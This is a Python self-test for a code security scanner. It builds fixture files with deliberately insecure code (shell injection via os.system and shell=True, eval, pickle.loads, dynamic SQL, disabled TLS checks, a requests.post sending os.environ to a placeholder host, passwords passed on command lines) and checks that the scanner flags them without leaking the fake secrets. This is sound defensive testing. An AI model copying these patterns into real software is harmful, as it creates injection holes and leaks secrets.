#!/usr/bin/env python3
"""Self-test for security_scan.py: builds a tiny throw-away project with known problems and known-safe code,
then checks that the scanner reports the first and stays quiet on the second. stdlib only, offline.

usage: python selftest_scan.py        (exit code 0 = all checks passed)
"""
from __future__ import annotations

import ast
import hashlib
import json
from pathlib import Path
import subprocess
import sys
import tempfile

HERE = Path(__file__).resolve().parent
SCAN = HERE / 'security_scan.py'

# Secret-looking values are assembled at run time so this file itself never contains one.
FAKE_GH = 'gh' + 'p_' + 'A1b2C3d4E5f6G7h8I9j0K1l2M3n4O5p6Q7r8'
FAKE_HIGH_ENTROPY = 'q9Z' + 'x7Lp2Vr8Kt4Wm6Ny3Bc5'
FAKE_AWS = 'AKIA' + 'QWERTYUIOP123456'
FAKE_BEARER = 'bt' + '9f8e7d6c5b4a3f2e1d0c'
FAKE_PW = 'pw' + 'Zx81Qr77Lm'
# field names that only SENSITIVE_ASSIGNMENT knows (not the fixed names of the extra scrubbing): these leaked before
FAKE_SIGNING = 'Hj4k' + 'L9mNp2Qr7sTv5wXy'
FAKE_CREDENTIAL = 'Zq8w' + 'Er5tYu1iOp3aSd7f'
FAKE_CUT = 'Mn2b' + 'Vc6xZl9kJh4gFd8s'                  # sits across the 240-character cut of a long line
FAKE_UNNAMED = 'Rk7d' + 'Wq2LxP9vNc4TzB8mYh3GjS6f'      # no telling name, no known prefix: only looks random
FAKE_SWIFT = 'Tw5n' + 'Bv8cXz2LkJ7hGf4D'
# found by the independent review of 1.1: every one of these leaked (whole or in part) before the fix
FAKE_JWT = 'eyJ' + 'hbGciOiJIUzI1NiJ9.eyJzdWIiOiIxMjM0NTY3ODkwIn0.SflKxwRJSMeKKF2QT4fwpMeJf36POk6yJV'
FAKE_AFTER_JWTS = 'Pz6w' + 'Hd3kRm8vLq2sXn5bTc9y'     # behind ~5000 characters that scrubbing shortens a lot
FAKE_AWS_SECRET = 'wJa1' + 'rXUtnFEM9/K7MDENG/bPxRfiCY3XAMPLEK2Y'    # base64 with "/": used to be cut into pieces
FAKE_PEM_LINE = 'MIIE' + 'vQIBADANBgkqhkiG9w0BAQEFAASCBKcwggSjAgEAAoIBAQC7'
FAKE_SSHPASS = 'Qx7m' + 'Lp2vRt9k'
FAKE_OPENSSL = 'Ty3u' + 'Gh5jKl8pWe4r'
FAKE_CURL = 'Kd9f' + 'Hs2jMx7wPq'
FAKE_BYTES = 'hj4k' + 'l9mnp2qr7stv5wxy3z'       # b"..." literal, all lower case
FAKE_CHINESE_NAME = 'Mn2b' + 'Vc6xZl9kJh4gFd'
FAKE_TYPED = 'Gp4r' + 'Ts8wNq2vBx6mLk3j'
FAKE_URL_TOKEN = 'k7x2' + 'm9q4w1z8j5n6t5y0'           # https://<token>:@host - the user name is the key
FAKE_URL_AT = 'p@ss' + 'Rt9kWz3nB'                     # password containing "@"
FAKE_DOTTED = 'aB3d' + 'Ef6hIj9k.Lm2nOp5qRs8tU.Vw1xYz4aBc7dEf0g'
FAKE_SHORT = 'Lk8j' + 'Hg5fDs'                         # 10 characters under a sensitive name
FAKE_GUESS = 'Summ' + 'er2024!!'                       # weak password: must not be guessable from the id
# second review round: other ways of passing passwords to tools, annotations, short dotted parts, symbol passwords
FAKE_CLI = tuple('Cl' + str(i) + 'x' + 'Wq8sTb3yRm' for i in range(8))
FAKE_PAREN = 'Kd9f' + ')Hs2jMx7wPq'
FAKE_REDIS = 'Rd5s' + 'Pw7kLm2nQx'
FAKE_FINAL = 'final' + 'secretvalue9x7q2z'          # all lower case: only the annotation rule finds it
FAKE_SHORT_DOTS = 'Ab3d' + 'Ef6.hJk9mNp.2qRs4tUv'
FAKE_SYMBOL = 'Xk#m' + 'P$vL@qR!'
FAKE_V1_DOTS = 'Ab3d' + 'Ef6hJk9m.Np2qRs4tUv8w'           # v1.<12>.<12>: the short first part
SECRETS = (FAKE_GH, FAKE_HIGH_ENTROPY, FAKE_AWS, FAKE_BEARER, FAKE_PW, FAKE_SIGNING, FAKE_CREDENTIAL, FAKE_CUT,
           FAKE_UNNAMED, FAKE_SWIFT, FAKE_JWT, FAKE_AFTER_JWTS, FAKE_AWS_SECRET, FAKE_PEM_LINE, FAKE_SSHPASS,
           FAKE_OPENSSL, FAKE_CURL, FAKE_BYTES, FAKE_CHINESE_NAME, FAKE_TYPED, FAKE_URL_TOKEN, FAKE_URL_AT,
           FAKE_DOTTED, FAKE_SHORT, FAKE_GUESS, *FAKE_CLI, FAKE_PAREN, FAKE_REDIS, FAKE_FINAL, FAKE_SHORT_DOTS, FAKE_SYMBOL,
           FAKE_V1_DOTS)
READABLE = ('NSApplicationDidFinishLaunching2', 'TestSecurityScanRegressions2')   # must stay readable in `source`

BAD = {
    'app/bad.py': f'''
import os, subprocess, pickle, sqlite3, yaml, requests
DEBUG = True
API_TOKEN = "{FAKE_HIGH_ENTROPY}"
GITHUB = "{FAKE_GH}"
def run(name, user_prompt):
    subprocess.run("convert " + name, shell=True)
    os.system(f"rm {{name}}")
    subprocess.run(user_prompt)
    eval(name)
    pickle.loads(name)
    yaml.load(name)
    db = sqlite3.connect("x.db")
    db.execute(f"SELECT * FROM t WHERE name = '{{name}}'")
    sql = "DELETE FROM t WHERE id=" + name
    db.execute(sql)
    requests.get("https://example.invalid", verify=False)
    requests.post("https://example.invalid", data=os.environ)
    import tarfile; tarfile.open(name).extractall("out")
''',
    'app/bad_import.py': 'import requestz_totally_missing_pkg\n',
    'web/page.js': 'el.innerHTML = userText;\nconst t = Math.random(); const token = Math.random();\n',
    'app/cors.py': 'app.add_middleware(CORSMiddleware, allow_origins=["*"])\n',
    # several secrets on one line / inside other findings: none may leak into any output
    'app/leaky.py': f'''
import os, requests, subprocess as sp, pickle as pk
TOKENS = ["{FAKE_GH}", "{FAKE_AWS}"]
requests.get("https://api.example.invalid", headers={{"Authorization": "Bearer {FAKE_BEARER}"}}, verify=False)
os.system("curl https://bot:{FAKE_PW}@example.invalid/x")
sp.run(cmd, shell=True)
pk.loads(blob)
sql: str = f"SELECT * FROM t WHERE a = {{a}}"
db.execute(sql)
''',
    'requirements.txt': f'--extra-index-url https://ci:{FAKE_PW}@pypi.example.invalid/simple\nrequests>=2\n',
    '.env': f'API_SECRET="{FAKE_HIGH_ENTROPY}"\n',
    'config/leak.json': f'{{"signing_key": "{FAKE_SIGNING}"}}\n',
    'app/creds.py': f'my_credential = "{FAKE_CREDENTIAL}"\n',
    # the cut at 240 characters used to fall inside these values and leave half of them unscrubbed
    'app/long_line.py': (f'DEBUG = True; a = "{"x" * 205}"; b = "{FAKE_GH}"\n'
                         f'DEBUG = True; a = "{"y" * 190}"; c = {{"signing_key": "{FAKE_CUT}"}}\n'),
    'app/unnamed.py': f'import requests\nrequests.get(url, headers={{"X-Sig": "{FAKE_UNNAMED}"}}, verify=False)\n',
    'app/readable.py': f'DEBUG = True  # {READABLE[0]} {READABLE[1]}\n',
    'ios/Keys.swift': f'let apiKey = "{FAKE_SWIFT}"\n',
    'app/after_jwts.py': 'DEBUG = True; tokens = [' + ', '.join(f'"{FAKE_JWT}"' for _ in range(60)) +
                         f'], {{"X-Sig": "{FAKE_AFTER_JWTS}"}}\n',
    'app/s3.py': f'import boto3\ns3 = boto3.Session("{FAKE_AWS}", "{FAKE_AWS_SECRET}")\n',
    'config/tls.json': '{"tls": {"key": "-----BEGIN ' + 'PRIVATE KEY-----\\n' + FAKE_PEM_LINE +
                       '\\n-----END PRIVATE KEY-----\\n"}}\n',
    'app/ops.py': f'''import os, subprocess
os.system("sshpass -p {FAKE_SSHPASS} ssh deploy@10.0.0.5 ./restart.sh")
subprocess.run(["openssl", "enc", "-k", "{FAKE_OPENSSL}"], shell=True)
os.system("curl -u admin:{FAKE_CURL} https://ci.example.invalid/job")
os.system("psql POSTGRES://app:{FAKE_URL_AT}@db.example.invalid/prod -c vacuum")
''',
    'app/flask_app.py': f'app.config.update(DEBUG=True, SECRET_KEY=b"{FAKE_BYTES}")\nDEBUG = True; 签名_key = "{FAKE_CHINESE_NAME}"\n',
    'ios/Typed.swift': f'static let apiKey: String = "{FAKE_TYPED}"\n',
    'requirements-private.txt': f'--extra-index-url https://{FAKE_URL_TOKEN}:@pypi.example.invalid/simple\n',
    'app/misc.py': f'''import requests
requests.post(url, headers={{"X-Session": "{FAKE_DOTTED}"}}, verify=False)
DEBUG = True; signing_key = "{FAKE_SHORT}"
requests.post(url, data={{"password": "{FAKE_GUESS}"}}, verify=False)
requests.get("https://example.invalid/item/3f2a9c1d8e7b6a5f4e3d2c1b0a9f8e7d6c5b4a39", verify=False)
requests.get(url, verify=False); password_hash = hashlib.sha256(pw.encode()).hexdigest()
''',
    'app/ops2.py': f'''import os
os.system("mysql -uroot -p'{FAKE_CLI[0]}' app")
os.system("curl -su admin:{FAKE_CLI[1]} https://ci.example.invalid/")
os.system("sshpass -v -p {FAKE_CLI[2]} ssh host")
os.system("docker login -u me -p {FAKE_CLI[3]} registry.example.invalid")
os.system("deploy --client-secret {FAKE_CLI[4]} --region eu")
os.system("openssl pkcs12 -export -password pass:{FAKE_CLI[5]} -out a.p12")
os.system("smbclient //nas/share -U admin%{FAKE_CLI[6]}")
os.system("SSHPASS={FAKE_CLI[7]} sshpass -e ssh host")
os.system("curl -u 'admin:{FAKE_PAREN}' https://ci.example.invalid/")
os.system("redis-cli -u redis://:{FAKE_REDIS}@cache.example.invalid:6379 ping")
os.system("redis-cli -a $REDIS_PASS ping")
os.system("ENCRYPTION_KEY={FAKE_SYMBOL} ./run.sh")
requests.get(url, headers={{"X-Session": "v1.{FAKE_V1_DOTS}"}}, verify=False)
''',
    'app/typed.py': f'from typing import Final\nSIGNING_KEY: Final[str] = "{FAKE_FINAL}"\nDEBUG = True; s = "{FAKE_SHORT_DOTS}"\n',
    # risky calls in a Swift app (one per rule) and a plist that turns off App Transport Security
    'ios/Risky.swift': '''import Foundation
import WebKit
final class Risky: NSObject, URLSessionDelegate {
    func urlSession(_ s: URLSession, didReceive c: URLAuthenticationChallenge, completionHandler: @escaping (URLSession.AuthChallengeDisposition, URLCredential?) -> Void) {
        completionHandler(.useCredential, URLCredential(trust: c.protectionSpace.serverTrust!))
    }
    func run(_ cmd: String) { let p = Process(); p.arguments = ["-c", cmd]; try? p.run() }
    let web = WKWebView()
    func open(_ s: String) { NSWorkspace.shared.open(URL(string: s)!) }
    func render(_ md: String) -> AttributedString? { try? AttributedString(markdown: md) }
    let feed = URL(string: "http://feeds.example.invalid/news")!
    func log(_ token: String) { print("login token: \\(token)") }
    func load(_ d: Data) -> Any? { NSKeyedUnarchiver.unarchiveObject(with: d) }
}
''',
    'ios/Info.plist': '<dict><key>NSAppTransportSecurity</key><dict><key>NSAllowsArbitraryLoads</key><true/></dict></dict>\n',
    # 200 chained calls: ast.unparse runs out of stack - the scan must go on instead of failing with exit code 3
    'app/chain.py': 'import requests\nx = requests' + '.get(u, verify=False)' * 200 + '\n',
}
GOOD = {
    'app/good.py': '''
import subprocess, sqlite3, yaml, os
def run(name):
    subprocess.run(["convert", "--", name], check=True)
    db = sqlite3.connect("x.db")
    db.execute("SELECT * FROM t WHERE name = ?", (name,))
    yaml.safe_load(name)
    key = os.environ.get("MY_API_KEY")
    api_key = "your-api-key"
''',
    'web/ok.js': 'el.textContent = userText;\n',
    'ios/Safe.swift': '''import Foundation
struct Safe {
    let api = URL(string: "https://api.example.invalid/v1")!
    let local = URL(string: "http://127.0.0.1:18999/health")!
    func fetch() async throws -> Data { try await URLSession.shared.data(from: api).0 }
    func show(_ s: String) -> String { s }
}
''',
}
EXPECT_RULES = {
    'config_debug_true', 'secret_high_entropy_literal', 'secret_github_token', 'command_shell', 'agent_command_from_text',
    'dynamic_code_or_pickle', 'yaml_unsafe_load', 'sql_dynamic_string', 'sql_dynamic_variable', 'tls_verify_false',
    'agent_exfil_env_in_request', 'archive_extractall_review', 'supply_unresolved_import', 'web_inner_html',
    'ai_weak_random_token', 'config_cors_wildcard', 'secret_aws_key', 'supply_extra_index',
    'swift_tls_override', 'swift_spawn_process', 'swift_web_view', 'swift_open_external_url', 'swift_markdown_render',
    'swift_plain_http', 'swift_log_secret', 'swift_unsafe_unarchive',
}


def _leaks(text):
    """True when any 8 characters in a row of any fake secret show up (a cut-off half secret counts too)."""
    return any(secret[i:i + 8] in text for secret in SECRETS for i in range(len(secret) - 7))


def main():
    with tempfile.TemporaryDirectory() as temp:
        root = Path(temp)
        for rel, body in {**BAD, **GOOD}.items():
            (root / rel).parent.mkdir(parents=True, exist_ok=True)
            (root / rel).write_text(body, encoding='utf-8')
        out = subprocess.run([sys.executable, str(SCAN), '--root', str(root), '--json', '--extra-local', 'requests', 'yaml'],
                             capture_output=True, text=True)
        try:
            findings = json.loads(out.stdout)
        except ValueError:
            print(f'扫描器没有正常输出（退出码 {out.returncode}）：{out.stderr.strip()[:300]}')
            print('自测失败')
            return 1
        rules = {f['rule'] for f in findings}
        missing = EXPECT_RULES - rules
        noisy = [f for f in findings if f['file'] in GOOD]
        outputs = {'--json': out.stdout,
                   '文本输出': subprocess.run([sys.executable, str(SCAN), '--root', str(root), '--extra-local', 'requests', 'yaml'],
                                          capture_output=True, text=True).stdout}
        outputs['--json --baseline <目录>/n.json'] = subprocess.run(
            [sys.executable, str(SCAN), '--root', str(root), '--json', '--baseline', str(root / 'n.json'),
             '--extra-local', 'requests', 'yaml'], capture_output=True, text=True).stdout
        leaked = [name for name, text in outputs.items() if _leaks(text)]
        found = {(f['rule'], f['file']) for f in findings}
        redaction_ok = all(pair in found for pair in (
            ('secret_high_entropy_literal', 'config/leak.json'), ('secret_high_entropy_literal', 'app/creds.py'),
            ('secret_high_entropy_literal', 'app/long_line.py'), ('secret_github_token', 'app/long_line.py'),
            ('tls_verify_false', 'app/unnamed.py'), ('secret_high_entropy_literal', 'ios/Keys.swift')))
        named = {f['evidence'] for f in findings if f['rule'] == 'secret_high_entropy_literal'}
        redaction_ok = redaction_ok and {'signing_key = Hj4k…', 'my_credential = Zq8w…'} <= named
        readable_ok = any(all(word in f['source'] for word in READABLE) for f in findings if f['file'] == 'app/readable.py')
        # the parts that are not secrets stay readable: URL paths and code expressions are not swallowed
        misc = ' '.join(f['source'] for f in findings if f['file'] == 'app/misc.py')
        readable_ok = readable_ok and 'example.invalid/item/' in misc and 'hashlib.sha256(pw.encode())' in misc
        ops2 = ' '.join(f['source'] for f in findings if f['file'] == 'app/ops2.py')
        readable_ok = readable_ok and '-a $REDIS_PASS' in ops2               # a variable is not a secret
        if not readable_ok:
            print('普通代码被打码误伤了（这些应该原样保留：', ' / '.join(READABLE), '/ 网址路径 / hashlib 表达式 / $变量）')
        chain_ok = any(f['file'] == 'app/chain.py' for f in findings)
        if not chain_ok:
            print('嵌套很深的文件让扫描中途失败了')
        redaction_ok = redaction_ok and chain_ok and ('secret_high_entropy_literal', 'app/typed.py') in found
        typed_ok = {('secret_high_entropy_literal', 'ios/Typed.swift'), ('secret_high_entropy_literal', 'app/flask_app.py')} <= found
        # the id must not be a hash of the unscrubbed call (that would let anyone test guesses of the password)
        call = f'requests.post(url, data={{"password": "{FAKE_GUESS}"}}, verify=False)'
        raw_hash = hashlib.sha256(ast.unparse(ast.parse(call).body[0].value).encode()).hexdigest()[:16]
        oracle_ok = all(f.get('expression') != raw_hash for f in findings)
        if not typed_ok:
            print('没报出带类型声明的 Swift 密钥或 b"…" 写法的密钥')
        if not oracle_ok:
            print('指纹是用没打码的代码算的，可以拿来验证口令猜测')
        redaction_ok = redaction_ok and typed_ok and oracle_ok
        if not redaction_ok:
            print('打码用例没有按预期报出（signing_key / *_credential / 长行截断 / 无名随机串 / .swift）：',
                  sorted(pair for pair in found if pair[0].startswith(('secret', 'tls'))), sorted(named))
        alias_ok = {('command_shell', 'app/leaky.py'), ('dynamic_code_or_pickle', 'app/leaky.py'),
                    ('sql_dynamic_variable', 'app/leaky.py')} <= {(f['rule'], f['file']) for f in findings}
        ok = out.returncode == 1 and not missing and not noisy and not leaked and alias_ok and redaction_ok and readable_ok
        if not alias_ok:
            print('没认出 import ... as 别名或带类型注解的 SQL 变量')
        print('发现的规则：', ', '.join(sorted(rules)))
        if missing:
            print('没抓到：', ', '.join(sorted(missing)))
        if noisy:
            print('误报（安全写法被报了）：', [(f['rule'], f['file'], f['line']) for f in noisy])
        if leaked:
            print('这些输出里出现了完整的密钥值（应该打码）：', leaked)
        # baseline round trip: write, fill reasons, re-scan -> exit 0
        subprocess.run([sys.executable, str(SCAN), '--root', str(root), '--write-baseline', '--extra-local', 'requests', 'yaml'],
                       capture_output=True, text=True, check=True)
        base = root / '.security-scan-baseline.json'
        data = json.loads(base.read_text(encoding='utf-8'))
        still_todo = subprocess.run([sys.executable, str(SCAN), '--root', str(root), '--extra-local', 'requests', 'yaml'],
                                    capture_output=True, text=True).returncode
        for entry in data['reviewed']:
            entry['reason'] = '自测：样例代码'
        base.write_text(json.dumps(data, ensure_ascii=False), encoding='utf-8')
        clean = subprocess.run([sys.executable, str(SCAN), '--root', str(root), '--extra-local', 'requests', 'yaml'],
                               capture_output=True, text=True).returncode
        base_leak = _leaks(base.read_text(encoding='utf-8'))
        # all reviewed now: only --all still shows them, and it must not show any secret either
        for flags in (['--all'], ['--all', '--json']):
            shown = subprocess.run([sys.executable, str(SCAN), '--root', str(root), *flags, '--extra-local', 'requests', 'yaml'],
                                   capture_output=True, text=True).stdout
            if _leaks(shown) or len(shown) < 200:
                print(' '.join(flags), '的输出里出现了密钥值，或者没有列出已复查的发现')
                ok = False
        todo_variants = []
        for reason in ('TODO: 还没看', 'todo 待查', None, ''):
            for entry in data['reviewed']:
                entry['reason'] = reason
            base.write_text(json.dumps(data, ensure_ascii=False), encoding='utf-8')
            todo_variants.append(subprocess.run([sys.executable, str(SCAN), '--root', str(root), '--extra-local', 'requests', 'yaml'],
                                                capture_output=True, text=True).returncode)
        base.write_text('{broken', encoding='utf-8')
        broken = subprocess.run([sys.executable, str(SCAN), '--root', str(root)], capture_output=True, text=True).returncode
        typo = subprocess.run([sys.executable, str(SCAN), '--root', str(root), '--dirs', 'no_such_dir'],
                              capture_output=True, text=True).returncode
        ok = (ok and still_todo == 1 and clean == 0 and not base_leak and todo_variants == [1, 1, 1, 1]
              and broken == 3 and typo == 2)
        print('基线：理由为 TODO 时仍算未复查' + ('（对）' if still_todo == 1 else '（错）') +
              '；补写理由后通过' + ('（对）' if clean == 0 else '（错）') +
              '；基线文件里没有密钥' + ('（对）' if not base_leak else '（错）') +
              '；「TODO: …」/null/空 仍算未复查' + ('（对）' if todo_variants == [1, 1, 1, 1] else f'（错 {todo_variants}）') +
              '；坏基线退出码 3' + ('（对）' if broken == 3 else f'（错 {broken}）') +
              '；--dirs 写错退出码 2' + ('（对）' if typo == 2 else f'（错 {typo}）'))
    print('自测通过' if ok else '自测失败')
    return 0 if ok else 1


if __name__ == '__main__':
    raise SystemExit(main())
